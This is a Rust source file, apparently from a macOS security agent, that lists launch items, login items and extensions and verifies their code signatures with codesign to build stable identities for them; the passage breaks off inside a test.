        let file = |p: &Program| {
            if p.replaceable {
                json!([p.path, p.signature.identity(), "replaceable"])
            } else {
                json!([p.path, p.signature.identity()])
            }
        };
        // A system extension's program is in the copy macOS staged under a new UUID on each
        // update, so its path is left out: the item's path and the signature's identity say
        // what runs. An update signed by the same Developer ID or App Store team keeps the
        // dismissal; any other signature is keyed by content (see `Signature::identity`).
        let program = self.program.as_ref().map(|p| match self.kind {
            ItemKind::SystemExtension => json!([p.signature.identity()]),
            ItemKind::LaunchDaemon
            | ItemKind::LaunchAgent
            | ItemKind::UserLaunchAgent
            | ItemKind::AppLaunchAgent
            | ItemKind::AppLaunchDaemon
            | ItemKind::LoginItem
            | ItemKind::OpenAtLogin
            | ItemKind::KernelExtension
            | ItemKind::SafariExtension
            | ItemKind::LoadedJob => file(p),
        });
        let mut identity = json!({
            "program": program,
            "scripts": self.scripts.iter().map(file).collect::<Vec<_>>(),
            "arguments": self.arguments,
            "environment": self.environment,
            "user_name": self.user_name,
            "run_at_load": self.run_at_load,
            "disabled": self.disabled,
            "unread": self.stamp,
        });
        // Only when set, so the identity of a launch folder's item, and the dismissal it
        // keys, stays as it was before these records were read.
        if let Some(switches) = self.login_items {
            identity["login_items"] = json!(switches);
        }
        if let Some(record) = &self.system_extension {
            identity["system_extension"] = json!(record);
        }
        if let Some(loaded) = &self.launchd {
            identity["launchd"] = json!([loaded.domain, loaded.loaded_from, loaded.parent_bundle]);
        }
        if let Some(info) = &self.codeless_info {
            identity["codeless_info"] = json!(info);
        }
        identity.to_string()
    }
}

/// The keys of a launchd job that the agent reads; the rest are ignored.
#[derive(Debug, Default, Deserialize)]
#[serde(rename_all = "PascalCase")]
struct Job {
    label: Option<String>,
    program: Option<String>,
    bundle_program: Option<String>,
    program_arguments: Option<Vec<String>>,
    working_directory: Option<String>,
    run_at_load: Option<bool>,
    keep_alive: Option<plist::Value>,
    disabled: Option<bool>,
    user_name: Option<String>,
    environment_variables: Option<BTreeMap<String, plist::Value>>,
}

/// Reads every item in `folders`: a property list in a launch folder, a `.kext` bundle in
/// `/Library/Extensions`. A folder that does not exist has none; one that cannot be
/// listed is recorded as a problem of its [`InventorySource::LaunchFolder`], a failure unless
/// permission was denied (see [`InventoryError::is_failure`]). A signature check that could not
/// run is a failure too, and its item is kept with the program `unreadable`, so the agent still
/// sees it.
fn launch_items(
    inventory: &mut Inventory,
    folders: &[(ItemKind, PathBuf)],
    checker: &Checker<'_>,
) -> Vec<Item> {
    let mut listed = Vec::new();
    for (kind, folder) in folders {
        match list(folder) {
            Ok(paths) => listed.extend(paths.into_iter().map(|path| Listed::Entry {
                kind: *kind,
                folder,
                path,
            })),
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(source) => listed.push(Listed::Unlisted { folder, source }),
        }
    }
    let read = checker.read_each(&listed, |listed| {
        let Listed::Entry { kind, path, .. } = listed else {
            return None;
        };
        let mut failures = Vec::new();
        let item = match kind {
            // The kernel loads only bundles named `.kext`, so nothing else in the folder runs.
            ItemKind::KernelExtension if path.extension() != Some("kext".as_ref()) => {
                return None;
            }
            ItemKind::KernelExtension => bundle_item(*kind, path, checker, &mut failures),
            ItemKind::LaunchDaemon
            | ItemKind::LaunchAgent
            | ItemKind::UserLaunchAgent
            | ItemKind::AppLaunchAgent
            | ItemKind::AppLaunchDaemon
            | ItemKind::LoginItem
            | ItemKind::OpenAtLogin
            | ItemKind::SystemExtension
            | ItemKind::SafariExtension
            | ItemKind::LoadedJob => read_item(*kind, path, checker, &mut failures),
        };
        Some((item, failures))
    });
    let mut items = Vec::new();
    for (listed, read) in listed.into_iter().zip(read) {
        match (listed, read) {
            (Listed::Unlisted { folder, source }, _) => {
                let path = folder.to_owned();
                inventory.fail(
                    InventorySource::LaunchFolder { path: text(folder) },
                    InventoryError::Io { path, source },
                );
            }
            (Listed::Entry { folder, .. }, None) => {
                let what = "reading launch items".to_owned();
                // The sweep keeps no report of a cancelled inventory, so which source does not
                // matter.
                inventory.fail(
                    InventorySource::LaunchFolder { path: text(folder) },
                    InventoryError::Cancelled { what },
                );
                return items;
            }
            (Listed::Entry { .. }, Some(None)) => {}
            (Listed::Entry { .. }, Some(Some((item, failures)))) => {
                for e in failures {
                    let path = item.path.clone();
                    inventory.fail(InventorySource::LaunchItem { path }, e);
                }
                items.push(item);
            }
        }
    }
    items
}

/// What [`launch_items`] finds in its folders, in order.
#[derive(Debug)]
enum Listed<'a> {
    /// An entry of a launch folder, which may be an item.
    Entry {
        kind: ItemKind,
        folder: &'a Path,
        path: PathBuf,
    },
    /// A launch folder that could not be listed.
    Unlisted { folder: &'a Path, source: io::Error },
}

/// Reads what Background Task Management records in `folder` that no launch folder shows, an
/// item per path. The same item can be recorded for several users, each with their own
/// switches: it runs if it runs for any of them, so a record with both switches on replaces
/// one without. Otherwise the first is kept: an item enabled for one user and allowed for
/// another runs for neither.
/// Its failures are of [`InventorySource::BackgroundItems`]; a check of one item that could not
/// run is of that item's [`InventorySource::LaunchItem`], as in [`launch_items`].
fn background_items(inventory: &mut Inventory, folder: &Path, checker: &Checker<'_>) -> Vec<Item> {
    let mut failures = Vec::new();
    let entries = background::read(folder, &mut failures);
    for e in failures {
        inventory.fail(InventorySource::BackgroundItems, e);
    }
    // By the item's path as the bundle and an issue name it, unplaced records included.
    let mut at: HashMap<String, usize> = HashMap::new();
    let mut unique: Vec<(String, background::Entry)> = Vec::new();
    for entry in entries {
        let shown = match &entry.place {
            Place::Found(path) => text(path),
            Place::Unplaced { shown, .. } => shown.clone(),
        };
        match at.entry(shown.clone()) {
            Entry::Occupied(index) => {
                let seen = &mut unique[*index.get()].1.switches;
                if entry.switches.runs() {
                    *seen = entry.switches;
                }
            }
            Entry::Vacant(slot) => {
                slot.insert(unique.len());
                unique.push((shown, entry));
            }
        }
    }
    let read = checker.read_each(&unique, |(_, entry)| {
        let mut failures = Vec::new();
        let item = match (&entry.place, entry.kind) {
            (Place::Unplaced { shown, why }, kind) => {
                Item::unread(kind, shown.clone(), why.clone(), None)
            }
            (Place::Found(path), kind @ (ItemKind::LoginItem | ItemKind::OpenAtLogin)) => {
                bundle_item(kind, path, checker, &mut failures)
            }
            (Place::Found(path), kind) => read_item(kind, path, checker, &mut failures),
        };
        (item, failures)
    });
    let mut items = Vec::new();
    for ((shown, entry), read) in unique.into_iter().zip(read) {
        let Some((mut item, failures)) = read else {
            let what = "reading login items".to_owned();
            inventory.fail(
                InventorySource::BackgroundItems,
                InventoryError::Cancelled { what },
            );
            return items;
        };
        if item.label.is_none() {
            item.label = entry.name;
        }
        item.login_items = Some(entry.switches);
        for e in failures {
            let path = shown.clone();
            inventory.fail(InventorySource::LaunchItem { path }, e);
        }
        items.push(item);
    }
    items
}

/// A login item, an app that opens at login, or an extension: the bundle at `bundle`, which runs
/// its executable. A bundle that is not there is kept with the bundle as its `missing` program.
/// A kernel extension with no executable (a codeless one, whose `Info.plist` only matches a
/// driver to devices) has no `program`: its signature is on the bundle, which [`signature`]
/// does not check, since it reads only regular files.
fn bundle_item(
    kind: ItemKind,
    bundle: &Path,
    checker: &Checker<'_>,
    failures: &mut Vec<InventoryError>,
) -> Item {
    let shown = text(bundle);
    let unread = |error: String| {
        let info = bundle.join("Contents/Info.plist");
        let stamp = fs::symlink_metadata(info).ok().map(|m| stamp(&m));
        Item::unread(kind, shown.clone(), error, stamp)
    };
    let (program, codeless_info) = match bundle_executable(bundle) {
        Ok(Bundled::Program(program)) => (Some(checker.check(program, failures)), None),
        Ok(Bundled::Codeless(info)) if kind == ItemKind::KernelExtension => (None, Some(info)),
        Ok(Bundled::Codeless(_)) => {
            return unread("its Info.plist names no CFBundleExecutable".to_owned());
        }
        Err(error) => return unread(error),
    };
    Item {
        program,
        run_at_load: true,
        codeless_info,
        ..Item::new(kind, shown)
    }
}

/// The file macOS runs for the bundle at `bundle`: `Contents/MacOS/` and its `Info.plist`'s
/// `CFBundleExecutable`. The bundle itself when it is not there, which [`checked`] calls
/// `missing`, or when it is a file, not a bundle: Open at Login also takes a script or a
/// program, whose own signature is then checked.
fn bundle_executable(bundle: &Path) -> Result<Bundled, String> {
    /// The one key read from `Info.plist`.
    #[derive(Debug, Deserialize)]
    struct Info {
        #[serde(rename = "CFBundleExecutable")]
        executable: Option<String>,
    }
    match fs::symlink_metadata(bundle) {
        Err(e) if e.kind() == io::ErrorKind::NotFound => {
            return Ok(Bundled::Program(bundle.to_owned()));
        }
        Err(e) => return Err(format!("cannot read the bundle: {e}")),
        Ok(meta) if meta.is_file() => return Ok(Bundled::Program(bundle.to_owned())),
        Ok(_) => {}
    }
    let info = bundle.join("Contents/Info.plist");
    let bytes = paths::read_capped(&info, PLIST_LIMIT + 1)
        .map_err(|e| format!("cannot read its Info.plist: {e}"))?;
    if bytes.len() as u64 > PLIST_LIMIT {
        return Err(format!(
            "its Info.plist is more than the {PLIST_LIMIT} bytes read"
        ));
    }
    let info: Info =
        plist::from_bytes(&bytes).map_err(|e| format!("its Info.plist does not parse: {e}"))?;
    let Some(executable) = info.executable else {
        return Ok(Bundled::Codeless(bytes));
    };
    let program =
        inside(bundle, &Path::new("Contents/MacOS").join(&executable)).ok_or_else(|| {
            format!(
                "its Info.plist names the executable {executable:?}, which is not in the bundle"
            )
        })?;
    Ok(Bundled::Program(program))
}

/// What a bundle runs, as [`bundle_executable`] finds it.
#[derive(Debug)]
enum Bundled {
    /// The executable its `Info.plist` names.
    Program(PathBuf),
    /// No executable: its `Info.plist`, as read.
    Codeless(Vec<u8>),
}

/// `relative` under `bundle`, unless it is absolute or steps out with `..`, which `join` would
/// follow out of the app.
fn inside(bundle: &Path, relative: &Path) -> Option<PathBuf> {
    relative
        .components()
        .all(|part| matches!(part, std::path::Component::Normal(_)))
        .then(|| bundle.join(relative))
}

/// The entries of `folder`, sorted. Hidden ones are kept, since launchd loads them too; only
/// Finder's `.DS_Store` is skipped.
fn list(folder: &Path) -> io::Result<Vec<PathBuf>> {
    let mut paths = Vec::new();
    for entry in fs::read_dir(folder)? {
        let entry = entry?;
        if entry.file_name() != ".DS_Store" {
            paths.push(entry.path());
        }
    }
    paths.sort();
    Ok(paths)
}

/// Reads one item and checks what it runs. A property list that cannot be read is an item with
/// its `error`; a check that cannot run is pushed to `failures`.
fn read_item(
    kind: ItemKind,
    path: &Path,
    checker: &Checker<'_>,
    failures: &mut Vec<InventoryError>,
) -> Item {
    let shown_path = text(path);
    let job = match read_job(path) {
        Ok(job) => job,
        Err(error) => {
            // Without following a link, so a link cannot point the stamp elsewhere.
            let stamp = fs::symlink_metadata(path).ok().map(|m| stamp(&m));
            return Item::unread(kind, shown_path, error, stamp);
        }
    };
    let arguments = job.program_arguments.unwrap_or_default();
    let working_directory = job.working_directory.as_deref();
    let in_bundle = job
        .bundle_program
        .as_deref()
        .filter(|_| kind.in_app_bundle())
        .and_then(|name| Some((app_of(path)?, name)));
    let program = match in_bundle {
        Some((app, name)) => Some(match inside(app, Path::new(name)) {
            Some(program) => checker.check(program, failures),
            None => Program {
                path: PathBuf::from(name),
                signature: Signature::Unreadable {
                    detail: "its BundleProgram is not a path inside the app, so it was not checked"
                        .to_owned(),
                    stamp: None,
                },
                replaceable: false,
            },
        }),
        None => job
            .program
            .as_deref()
            .or(arguments.first().map(String::as_str))
            .map(|name| checker.check(resolve(name, working_directory), failures)),
    };
    let scripts = match &program {
        Some(program) => scripts(&program.path, &arguments)
            .into_iter()
            .map(|path| checker.check(path, failures))
            .collect(),
        None => Vec::new(),
    };
    let environment = job
        .environment_variables
        .unwrap_or_default()
        .into_iter()
        .map(|(name, value)| {
            let shown =
                shows_value(&name).then(|| value.as_string().unwrap_or("(not text)").to_owned());
            (name, shown)
        })
        .collect();
    Item {
        label: job.label,
        program,
        arguments,
        scripts,
        run_at_load: job.run_at_load.unwrap_or(false),
        keep_alive: job
            .keep_alive
            .is_some_and(|value| value.as_boolean() != Some(false)),
        disabled: job.disabled.unwrap_or(false),
        user_name: job.user_name,
        environment,
        ..Item::new(kind, shown_path)
    }
}

/// The app whose bundle holds the property list at `path`, which `SMAppService` requires to be
/// in the app's `Contents/Library/LaunchAgents` or `LaunchDaemons`.
fn app_of(path: &Path) -> Option<&Path> {
    let contents = path.parent()?.parent()?.parent()?;
    (contents.file_name()? == "Contents").then_some(contents.parent()?)
}

/// Parses the property list at `path`, or says why it cannot be read. A link or anything but a
/// regular file is refused by the open itself, so a file swapped for a FIFO cannot block the
/// read; the agent is told to report such an item.
fn read_job(path: &Path) -> Result<Job, String> {
    let bytes = paths::read_capped(path, PLIST_LIMIT + 1).map_err(|e| match e.kind() {
        io::ErrorKind::InvalidInput => "not a regular file (a link, a folder or a FIFO)".to_owned(),
        _ => format!("cannot read it: {e}"),
    })?;
    if bytes.len() as u64 > PLIST_LIMIT {
        return Err(format!("more than the {PLIST_LIMIT} bytes read"));
    }
    plist::from_bytes(&bytes).map_err(|e| format!("not a launchd property list: {e}"))
}

/// The file launchd runs for `name`: an absolute path as it is; a relative one under the job's
/// `WorkingDirectory`, or under `/`, where launchd starts a job without one (checked with
/// `launchctl submit` on macOS 27.2); a bare name at its first match on launchd's `PATH`. A
/// relative `WorkingDirectory` is returned unresolved and checked as unreadable, and a bare
/// name with no match as missing.
fn resolve(name: &str, working_directory: Option<&str>) -> PathBuf {
    if name.starts_with('/') {
        return PathBuf::from(name);
    }
    if name.contains('/') {
        let folder = working_directory.unwrap_or("/");
        return Path::new(folder).join(name);
    }
    LAUNCHD_PATH
        .iter()
        .map(|folder| Path::new(folder).join(name))
        .find(|candidate| candidate.is_file())
        .unwrap_or_else(|| PathBuf::from(name))
}

/// The files `program` runs besides itself, when it is an interpreter: the first argument
/// after the program's own name that is an absolute path, unless an [`INLINE_CODE`] option
/// comes first. Options and their values before it are skipped (`python3 -u /x.py`,
/// `osascript -l JavaScript /x.js`, `env python3 /x.py`). The first absolute path is taken even
/// when it is an option's value (`ruby -I /lib /x.rb` gives `/lib`); the agent reads the
/// arguments too.
///
/// Only `env` runs its argument as a program; every other interpreter runs it as a script,
/// whatever its name (`sh /x/sh` runs `/x/sh` as a shell script). So only after `env` does an
/// interpreter found there count as a program whose own script is looked for too, and both are
/// listed (`env /x/python3 /y.py` gives `/x/python3` and `/y.py`). A bare name `env` finds on
/// `PATH` (`env python3 /y.py`) is not resolved, so only `/y.py` is checked. The chain starts
/// at any interpreter-named path after `env`, even one a bare-named interpreter runs as its
/// script (`env python3 /x/python3 /y.py`): that checks one file too many, never one too few.
/// Each step reads a shorter list, so it ends.
fn scripts(program: &Path, arguments: &[String]) -> Vec<PathBuf> {
    if !is_interpreter(program) {
        return Vec::new();
    }
    for (i, argument) in arguments.iter().enumerate().skip(1) {
        let cluster_ending_in_c =
            argument.starts_with('-') && !argument.starts_with("--") && argument.ends_with('c');
        if INLINE_CODE.contains(&argument.as_str()) || cluster_ending_in_c {
            return Vec::new();
        }
        if argument.starts_with('/') {
            let path = PathBuf::from(argument);
            if program.file_name() == Some("env".as_ref()) && is_interpreter(&path) {
                let mut chain = scripts(&path, &arguments[i..]);
                chain.insert(0, path);
                return chain;
            }
            return vec![path];
        }
    }
    Vec::new()
}

fn is_interpreter(path: &Path) -> bool {
    path.file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| {
            let unversioned = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
            INTERPRETERS.contains(&name) || INTERPRETERS.contains(&unversioned)
        })
}

/// How many items are read at a time. Reading one is mostly waiting on `codesign`, up to six
/// runs one after another, so a few at once cut the wait without crowding the Mac.
const READERS: usize = 6;

/// Checks the signatures of the files the items run during one collection: each file once,
/// however many items run it, so that a sweep does not run `codesign` again for a helper
/// several jobs start.
#[derive(Debug)]
struct Checker<'a> {
    cancel: &'a Cancel,
    /// The signature of each file checked so far, by its path's exact bytes as the item gives
    /// it. Not a `PathBuf`, whose equality ignores a trailing `/` and `.` parts: `helper/` is no
    /// file where `helper` is one, and must not take its signature. A check in progress holds
    /// its path's lock, so another item that runs the same file waits for it instead of
    /// checking again.
    checked: Mutex<HashMap<OsString, Arc<Mutex<Option<Signature>>>>>,
    /// How many checks ran, for the tests to see that a file was checked once.
    #[cfg(test)]
    runs: AtomicUsize,
}

impl<'a> Checker<'a> {
    fn new(cancel: &'a Cancel) -> Self {
        Self {
            cancel,
            checked: Mutex::new(HashMap::new()),
            #[cfg(test)]
            runs: AtomicUsize::new(0),
        }
    }

    /// `path` with its signature. A check that cannot run leaves the file `unreadable` and
    /// goes to `failures`; it is not kept, so the next item that runs the file checks it again
    /// and records its own failure.
    fn check(&self, path: PathBuf, failures: &mut Vec<InventoryError>) -> Program {
        let slot = Arc::clone(
            self.checked
                .lock()
                .unwrap_or_else(PoisonError::into_inner)
                .entry(path.as_os_str().to_owned())
                .or_default(),
        );
        let mut slot = slot.lock().unwrap_or_else(PoisonError::into_inner);
        let signature = if let Some(signature) = &*slot {
            signature.clone()
        } else {
            #[cfg(test)]
            self.runs.fetch_add(1, Ordering::Relaxed);
            match signature(&path, self.cancel) {
                Ok(signature) => slot.insert(signature).clone(),
                Err(e) => {
                    let detail = format!("the check could not run: {e}");
                    failures.push(e);
                    Signature::Unreadable {
                        detail,
                        stamp: None,
                    }
                }
            }
        };
        Program {
            path,
            signature,
            replaceable: false,
        }
    }

    /// `read` of each of `inputs`, in their order, reading up to [`READERS`] at a time. Once
    /// the collection is cancelled, an input not yet started is `None`.
    fn read_each<T: Sync, R: Send>(
        &self,
        inputs: &[T],
        read: impl Fn(&T) -> R + Sync,
    ) -> Vec<Option<R>> {
        parallel::map(inputs, READERS, |input| {
            (!self.cancel.is_cancelled()).then(|| read(input))
        })
    }
}

/// A file's code signature, as `codesign` verifies it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "status", rename_all = "snake_case")]
enum Signature {
    /// No file at the path: the job fails to start, or starts whatever is put there later.
    Missing,
    /// Not a regular file, a relative path launchd resolves elsewhere, or a file this user
    /// cannot read (an executable with mode `0111` runs, but cannot be read). `stamp` is its
    /// size and modification time when they could be read.
    Unreadable {
        detail: String,
        stamp: Option<String>,
    },
    /// Not signed at all.
    Unsigned { sha256: String },
    /// Signed, but the signature does not verify: the file changed after it was signed.
    Invalid { detail: String, cdhash: String },
    /// Signed by Apple: part of macOS or an Apple app.
    Apple,
    /// Signed with a certificate Apple issued, of the kind in `certificate`, to `team` when the
    /// signature names one (checked by requirement, not taken from the signature's claim).
    AppleIssued {
        certificate: Certificate,
        authority: Option<String>,
        team: Option<String>,
        cdhash: String,
    },
    /// Signed with a certificate Apple did not issue (or not to the team it names), which
    /// Gatekeeper does not trust. Its names are the signer's own claim.
    OtherIssuer {
        authority: Option<String>,
        team: Option<String>,
        cdhash: String,
    },
    /// Signed with no identity, as the linker signs every arm64 build.
    AdHoc { cdhash: String },
}

/// The kind of certificate Apple issued, told apart by the leaf certificate's marker
/// extensions (Apple's object identifiers `1.2.840.113635.100.6.1.13` and `...6.1.9`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
enum Certificate {
    /// Developer ID Application: the certificate for software shipped outside the App Store.
    DeveloperId,
    /// Mac App Store.
    AppStore,
    /// Any other, such as Apple Development, which every Apple ID can get for free.
    Other,
}

impl Certificate {
    /// The requirement clause that holds only for this kind, after `anchor apple generic`.
    fn clause(self) -> &'static str {
        match self {
            Self::DeveloperId => " and certificate leaf[field.1.2.840.113635.100.6.1.13] exists",
            Self::AppStore => " and certificate leaf[field.1.2.840.113635.100.6.1.9] exists",
            Self::Other => "",
        }
    }

    fn name(self) -> &'static str {
        match self {
            Self::DeveloperId => "developer_id",
            Self::AppStore => "app_store",
            Self::Other => "other",
        }
    }
}

impl Signature {
    /// Who stands behind the file, as part of an item's identity. Only a team that Apple
    /// issued a Developer ID or App Store certificate to survives an update; every other
    /// identity is the file's own (its hash, or its size and modification time when it cannot
    /// be read), since the names in it are the signer's claim. A free Apple Development
    /// certificate is keyed by content too, as anyone can get one.
    fn identity(&self) -> String {
        match self {
            Self::Missing => "missing".to_owned(),
            // Without a stamp (a folder on the way this user may not enter, or a check that
            // could not run) the reason is all there is: a replacement there is not seen until
            // the reason changes. Accepted, as the file could not be checked.
            Self::Unreadable { stamp, detail } => {
                format!("unreadable:{}", stamp.as_deref().unwrap_or(detail))
            }
            Self::Unsigned { sha256 } => format!("sha256:{sha256}"),
            Self::Invalid { cdhash, .. } => format!("invalid:{cdhash}"),
            Self::Apple => "apple".to_owned(),
            Self::AppleIssued {
                certificate: certificate @ (Certificate::DeveloperId | Certificate::AppStore),
                team: Some(team),
                ..
            } => format!("{}:{team}", certificate.name()),
            Self::AppleIssued { cdhash, .. }
            | Self::OtherIssuer { cdhash, .. }
            | Self::AdHoc { cdhash } => format!("cdhash:{cdhash}"),
        }
    }
}

/// Checks the signature of the file at `path`: what `codesign -d` shows, whether it
/// verifies, and who issued the certificate. The names `codesign -d` shows are the signer's
/// claim (a self-signed certificate can be called "Software Signing", and claim any team); only
/// a requirement check (`-R=anchor apple`) tests who issued it, and to which team.
fn signature(path: &Path, cancel: &Cancel) -> Result<Signature, InventoryError> {
    // launchd resolves a relative path against the job's `WorkingDirectory`, and a bare name on
    // its `PATH`, which `resolve` already did where it could; Vigil's own folder says nothing
    // about either.
    if !path.is_absolute() {
        if path.components().count() == 1 {
            return Ok(Signature::Missing);
        }
        let detail = "a relative path under a relative WorkingDirectory; not checked".to_owned();
        return Ok(Signature::Unreadable {
            detail,
            stamp: None,
        });
    }
    let metadata = match fs::metadata(path) {
        Ok(metadata) => metadata,
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(Signature::Missing),
        Err(e) => {
            let detail = e.to_string();
            return Ok(Signature::Unreadable {
                detail,
                stamp: None,
            });
        }
    };
    let unreadable = |detail: String| Signature::Unreadable {
        detail,
        stamp: Some(stamp(&metadata)),
    };
    // A FIFO would block `shasum`, and a folder is no program.
    if !metadata.is_file() {
        return Ok(unreadable("not a regular file".to_owned()));
    }
    let Some(file) = path.to_str() else {
        return Ok(unreadable("the path is not UTF-8".to_owned()));
    };

    let shown = tool(CODESIGN, &["-d", "--verbose=4", file], cancel)?;
    if !shown.success {
        if shown.stderr.contains("code object is not signed at all") {
            let sha256 = sha256(file, cancel)?;
            return Ok(Signature::Unsigned { sha256 });
        }
        return Ok(unreadable(first_line(&shown.stderr)));
    }
    let shown = Shown::parse(&shown.stderr);
    // Every signed file has a code directory hash. Without one the output changed shape, and
    // the identities built on it would all be the same, so a dismissal would outlive any
    // replacement.
    let Some(cdhash) = shown.cdhash else {
        return Ok(unreadable("codesign -d printed no CDHash".to_owned()));
    };

    // `--ignore-resources`: for a bundle's main executable, `--verify` otherwise hashes every
    // resource of the bundle, which for Keynote took 1.43 s against 0.16 s (macOS 27.2), and a
    // sweep checks every launch item's program again. KnockKnock skips them the same way
    // (kSecCSDoNotValidateResources; docs/spec.md, Mac host checks, links its source).
    // Accepted: a changed file elsewhere in the bundle, such as a framework the program loads,
    // is not seen; that is for the dylib check to find.
    let verified = tool(
        CODESIGN,
        &["--verify", "--strict", "--ignore-resources", file],
        cancel,
    )?;
    if !verified.success {
        let detail = first_line(&verified.stderr);
        return Ok(Signature::Invalid { detail, cdhash });
    }
    if shown.adhoc {
        return Ok(Signature::AdHoc { cdhash });
    }
    if satisfies(file, "anchor apple", cancel)? {
        return Ok(Signature::Apple);
    }
    let Shown {
        authority, team, ..
    } = shown;
    match apple_certificate(file, team.as_deref(), cancel)? {
        Some(certificate) => Ok(Signature::AppleIssued {
            certificate,
            authority,
            team,
            cdhash,
        }),
        None => Ok(Signature::OtherIssuer {
            authority,
            team,
            cdhash,
        }),
    }
}

/// The kind of certificate Apple issued for the signature of `file`, issued to `team` when the
/// signature names one; `None` when Apple did not issue it, or not to that team.
fn apple_certificate(
    file: &str,
    team: Option<&str>,
    cancel: &Cancel,
) -> Result<Option<Certificate>, InventoryError> {
    let Some(to_team) = team_clause(team) else {
        return Ok(None);
    };
    for certificate in [
        Certificate::DeveloperId,
        Certificate::AppStore,
        Certificate::Other,
    ] {
        let requirement = format!("anchor apple generic{}{to_team}", certificate.clause());
        if satisfies(file, &requirement, cancel)? {
            return Ok(Some(certificate));
        }
    }
    Ok(None)
}

/// Whether the signature of `file` satisfies `requirement`, leaving out the bundle's resources
/// as `signature` does.
fn satisfies(file: &str, requirement: &str, cancel: &Cancel) -> Result<bool, InventoryError> {
    let requirement = format!("-R={requirement}");
    let args = ["--verify", "--ignore-resources", &requirement, file];
    Ok(tool(CODESIGN, &args, cancel)?.success)
}

/// The requirement clause that binds the leaf certificate to the claimed `team`: empty when
/// the signature claims none, `None` when the claim is no team ID. A team ID is ten letters and
/// digits; a claim of anything else is no team Apple issued a certificate to, and is kept out
/// of the requirement, whose language it could otherwise extend.
fn team_clause(team: Option<&str>) -> Option<String> {
    match team {
        Some(team) if is_team_id(team) => {
            Some(format!(" and certificate leaf[subject.OU] = \"{team}\""))
        }
        Some(_) => None,
        None => Some(String::new()),
    }
}

fn is_team_id(claim: &str) -> bool {
    claim.len() == 10 && claim.bytes().all(|b| b.is_ascii_alphanumeric())
}

/// A file's size and modification time, for an identity where its content cannot be read.
fn stamp(metadata: &fs::Metadata) -> String {
    format!(
        "{} bytes, modified {}.{:09}",
        metadata.size(),
        metadata.mtime(),
        metadata.mtime_nsec()
    )
}

/// What `codesign -d --verbose=4` prints on stderr, as far as a signature's identity goes.
#[derive(Debug, Default, PartialEq, Eq)]
struct Shown {
    /// The first `Authority=` line: the leaf certificate's name.
    authority: Option<String>,
    /// `TeamIdentifier=`, unless "not set".
    team: Option<String>,
    cdhash: Option<String>,
    /// Whether it printed `Signature=adhoc`.
    adhoc: bool,
}

impl Shown {
    fn parse(stderr: &str) -> Self {
        let mut shown = Self::default();
        for line in stderr.lines() {
            let Some((name, value)) = line.split_once('=') else {
                continue;
            };
            let value = value.trim().to_owned();
            match name {
                "Authority" if shown.authority.is_none() => shown.authority = Some(value),
                "TeamIdentifier" if value != "not set" => shown.team = Some(value),
                "CDHash" => shown.cdhash = Some(value),
                "Signature" => shown.adhoc = value == "adhoc",
                _ => {}
            }
        }
        shown
    }
}

/// The SHA-256 of `file`, in hex.
fn sha256(file: &str, cancel: &Cancel) -> Result<String, InventoryError> {
    let output = tool(SHASUM, &["-a", "256", "--", file], cancel)?;
    match digest(&output.stdout) {
        Some(digest) if output.success => Ok(digest.to_owned()),
        _ => Err(InventoryError::Command {
            command: output.command,
            detail: output.detail,
        }),
    }
}

/// The hex SHA-256 that `shasum -a 256` prints first, or `None` when the output is not one.
fn digest(stdout: &str) -> Option<&str> {
    let digest = stdout.split_whitespace().next()?;
    (digest.len() == 64 && digest.bytes().all(|b| b.is_ascii_hexdigit())).then_some(digest)
}

/// Runs a system tool that must be there.
fn tool(program: &str, args: &[&str], cancel: &Cancel) -> Result<Output, InventoryError> {
    shipped(program, command::run_any_status(program, args, cancel)?)
}

/// The `output` of a system tool that must be there: one that is not is an error, not a tool to
/// skip.
fn shipped(program: &str, output: Option<Output>) -> Result<Output, InventoryError> {
    output.ok_or_else(|| InventoryError::Spawn {
        command: program.to_owned(),
        source: io::Error::new(io::ErrorKind::NotFound, "not found; it ships with macOS"),
    })
}

/// `path` as text, any byte that is not UTF-8 replaced, as every path in the bundle is.
fn text(path: &Path) -> String {
    path.to_string_lossy().into_owned()
}

fn first_line(text: &str) -> String {
    text.lines().next().unwrap_or_default().trim().to_owned()
}

#[cfg(test)]
mod tests {
    use std::os::unix::fs::PermissionsExt as _;

    use super::*;

    /// `codesign -d --verbose=4` of a Developer ID helper and of an ad-hoc build, trimmed to
    /// the lines read.
    const DEVELOPER_ID: &str = "Executable=/Library/PrivilegedHelperTools/com.docker.vmnetd
Identifier=com.docker.vmnetd
CDHash=0123abcd
Authority=Developer ID Application: Docker Inc (9BNSXJN65R)
Authority=Developer ID Certification Authority
Authority=Apple Root CA
TeamIdentifier=9BNSXJN65R
";
    const AD_HOC: &str = "Identifier=hippius_mem-1057e8020cc77b7d
CDHash=967e47372e37cc02d67c5f3dfe1efdb62c719c67
Signature=adhoc
TeamIdentifier=not set
";

    #[test]
    fn display_gives_the_leaf_authority_team_and_hash() {
        assert_eq!(
            Shown::parse(DEVELOPER_ID),
            Shown {
                authority: Some("Developer ID Application: Docker Inc (9BNSXJN65R)".to_owned()),
                team: Some("9BNSXJN65R".to_owned()),
                cdhash: Some("0123abcd".to_owned()),
                adhoc: false,
            }
        );
        assert_eq!(
            Shown::parse(AD_HOC),
            Shown {
                authority: None,
                team: None,
                cdhash: Some("967e47372e37cc02d67c5f3dfe1efdb62c719c67".to_owned()),
                adhoc: true,
            }
        );
    }

    #[test]
    fn signatures_of_real_files() {
        let tmp = tempfile::tempdir().unwrap();
        let cancel = Cancel::new();

        assert_eq!(
            signature(Path::new("/bin/ls"), &cancel).unwrap(),
            Signature::Apple
        );
        assert_eq!(
            signature(&tmp.path().join("gone"), &cancel).unwrap(),
            Signature::Missing
        );
        assert!(matches!(
            signature(tmp.path(), &cancel).unwrap(),
            Signature::Unreadable { stamp: Some(_), .. }
        ));
        // Behind a folder this user may not enter, a file is unreadable, not missing.
        let locked = tmp.path().join("locked");
        fs::create_dir(&locked).unwrap();
        fs::write(locked.join("tool"), "x").unwrap();
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
        let behind = signature(&locked.join("tool"), &cancel).unwrap();
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o755)).unwrap();
        assert!(
            matches!(&behind, Signature::Unreadable { stamp: None, .. }),
            "{behind:?}"
        );

        let script = tmp.path().join("run.sh");
        fs::write(&script, "hello\n").unwrap();
